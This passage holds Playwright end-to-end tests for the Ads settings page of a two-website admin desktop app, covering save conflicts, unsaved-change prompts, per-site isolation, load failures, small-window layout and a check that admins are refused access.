  await checkContrast(win, 'main', 'Ads: refused values');
  await picture('refused-1440-light');
  // the value it was refused for is gone: so are the reasons
  await sw('Ads on Legal pages').uncheck();
  await expect(t('ads-side-errors')).toHaveCount(0);
  await expect(t('ads-failure')).toHaveCount(0);
});

test('a change made elsewhere is not written over: the live values are offered', async () => {
  test.setTimeout(180_000);
  const text = JSON.parse((await commitsOf('mayobe')).at(-1)!.additions[0].text!);
  text.ads.amount = 'light';
  await elsewhere(text);
  const before = (await commitsOf('mayobe')).length;
  await pick('ads-amount', /^More/);
  await t('ads-save').click();
  await expect(t('ads-failure')).toContainText('The ads settings changed on the website after you opened them. Nothing was saved.', { timeout: 30_000 });
  expect(await commitsOf('mayobe')).toHaveLength(before);
  await t('ads-use-live').click();
  await expect(t('ads-amount').getByRole('radio', { name: /^Light/ })).toBeChecked();
  await expect(t('ads-save')).toBeDisabled();
  await pick('ads-amount', /^Balanced/);
  await save();
  expect((await storedAds('mayobe')).amount).toBe('balanced');
});

test('leaving with changes asks first', async () => {
  test.setTimeout(120_000);
  const before = (await commitsOf('mayobe')).length;
  await sw('Ads on Legal pages').check();
  await nav('Posts').click();
  const ask = win.getByRole('dialog', { name: 'Leave this page?' });
  await expect(ask).toContainText('They will be lost.');
  await ask.getByRole('button', { name: 'Cancel' }).click();
  await expect(sw('Ads on Legal pages')).toBeChecked();
  await nav('Posts').click();
  await ask.getByRole('button', { name: 'Leave', exact: true }).click();
  await expect(win.getByRole('heading', { name: 'Posts', level: 1 })).toBeVisible({ timeout: 20_000 });
  expect(await commitsOf('mayobe')).toHaveLength(before);
  await go('Ads');
  await expect(sw('Ads on Legal pages')).not.toBeChecked({ timeout: 20_000 });
  await nav('Posts').click(); // nothing changed: no question
  await expect(win.getByRole('heading', { name: 'Posts', level: 1 })).toBeVisible({ timeout: 20_000 });
});

test('the wildlife website has its own ads and no past papers part, and a save lands only there', async () => {
  test.setTimeout(240_000);
  await go('Ads');
  const [first, second] = [(await commitsOf('mayobe')).length, (await commitsOf('wildlife')).length];
  await work('Wildlife Universe');
  await expect(t('ads-line')).toHaveText('Off', { timeout: 20_000 });
  await expect(t('ads-row')).toHaveCount(0); // nothing of the first website shows here
  await expect(win.locator('main')).not.toContainText(/past papers/i);
  await expect(win.locator('main')).not.toContainText(/exam results/i);
  await expect(t('ads-pages-tabs').getByRole('radio')).toHaveCount(5);
  await add(banner(key(4), 300, 250), 'Adsterra 300x250');
  await t('ads-add-done').click();
  await sw('Ads on Wildlife Universe').check();
  await win.getByRole('radio', { name: /^I choose/ }).check();
  await checkContrast(win, 'main', 'Ads of a wildlife website');
  await pictures('wildlife', [1440, 420]);
  await save();
  const wild = await commitsOf('wildlife');
  expect(wild).toHaveLength(second + 1);
  expect(wild.at(-1)!.additions.map((a) => a.path)).toEqual(['content/site.json']);
  const now = await storedAds('wildlife');
  expect(now.pages).toEqual({ post: true, home: true, listing: true, page: true, papers: false, legal: false });
  expect(now.pool).toEqual([ab(key(4), 300, 250)]);
  expect(now.units.papersEnd).toEqual(none);
  expect(now.units.postText).toEqual({ phone: ab(key(4), 300, 250), desktop: ab(key(4), 300, 250) });
  expect(await commitsOf('mayobe')).toHaveLength(first); // the first website's repository was not written
  await work('Mayobe Bros');
  await expect(t('ads-row')).toHaveCount(4, { timeout: 20_000 });
  await expect(t('ads-save')).toBeDisabled();
});

test('a website whose file has no ads yet says so and offers nothing to save', async () => {
  test.setTimeout(120_000);
  const now = JSON.parse((await commitsOf('mayobe')).at(-1)!.additions[0].text!);
  const { ads: _gone, ...without } = now;
  await elsewhere(without);
  await go('Posts');
  await go('Ads');
  await expect(t('ads-not-ready')).toContainText('Ads are not ready on this website yet.', { timeout: 20_000 });
  await expect(t('ads-save')).toHaveCount(0);
  await expect(win.locator('main').getByRole('switch')).toHaveCount(0);
  await checkContrast(win, 'main', 'Ads: not ready');
  await picture('not-ready-1440-light');
  await elsewhere(now);
  await go('Posts');
  await go('Ads');
  await expect(t('ads-line')).toContainText('On.', { timeout: 20_000 });
});

test('a load that fails says so, and Try again brings the page', async () => {
  test.setTimeout(120_000);
  await go('Posts');
  await fetch(`${server.url}/__dev/fail`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ path: '/v1/site/settings', count: 1 }) });
  await go('Ads');
  await expect(t('ads-load-error')).toBeVisible({ timeout: 20_000 });
  await checkContrast(win, 'main', 'Ads: the load failed');
  await t('ads-load-error').getByRole('button', { name: 'Try again' }).click();
  await expect(t('ads-line')).toContainText('On.', { timeout: 20_000 });
});

test('the smallest window: nothing is cut off, and Save stays in sight while there are changes', async () => {
  await size(960, 640);
  await fits('960 x 640');
  await checkContrast(win, 'main', 'Ads: the smallest window');
  await sw('Ads on Legal pages').check();
  await expect(t('ads-save')).toBeInViewport();
  await t('ads-side').evaluate((e) => e.scrollIntoView({ block: 'start' }));
  await expect(t('ads-save')).toBeInViewport();
  await picture('sidebar-960-light');
  await t('ads-where').evaluate((e) => e.scrollIntoView({ block: 'start' }));
  await picture('where-960-light');
  await t('ads-discard').click();
  await expect(sw('Ads on Legal pages')).not.toBeChecked();
  await size(1440, 900);
  expect(asked.filter((u) => /example\.(com|net)|adsterra|adcash|acscdn|youradexchange|evil/.test(u))).toEqual([]);
});

test('an admin is not shown Ads on either website, and the server refuses them', async () => {
  test.setTimeout(240_000);
  const [first, second] = [(await commitsOf('mayobe')).length, (await commitsOf('wildlife')).length];
  const theirs = await launch(userDir(), server.url);
  try {
    await theirs.context().route(/^https:\/\//, (r) => r.abort());
    const w = await theirs.firstWindow();
    await expect(w.getByRole('heading', { name: 'Sign in' })).toBeVisible({ timeout: 20_000 });
    await size(1440, 900, theirs, w);
    await signInApp(w, ADMIN_EMAIL, ADMIN_PW, team.members[ADMIN_EMAIL], outboxOf(server.dataDir), 'dashboard');
    for (const site of ['Mayobe Bros', 'Wildlife Universe'] as const) {
      if (site === 'Wildlife Universe') await work(site, w);
      await expect(nav('Website', w)).toBeVisible({ timeout: 20_000 }); // the menu is there, for an admin
      await expect(nav('Ads', w)).toHaveCount(0);
      const got = (await w.evaluate(() => (window as any).e2eCall('site.get'))) as { ok: boolean; data: { groups: Record<string, unknown> } };
      expect(got.ok).toBe(true);
      expect(Object.keys(got.data.groups)).not.toContain('ads');
      expect(JSON.stringify(got.data)).not.toContain(HOST);
      const put = await w.evaluate((ads) => (window as any).e2eCall('site.put', { group: 'ads' }, { rev: 'a'.repeat(32), values: { ads } }), ALL_OFF);
      expect(put).toMatchObject({ ok: false, status: 403, error: 'forbidden' });
    }
  } finally {
    await theirs.close().catch(() => {});
  }
  expect(await commitsOf('mayobe')).toHaveLength(first);
  expect(await commitsOf('wildlife')).toHaveLength(second);
});
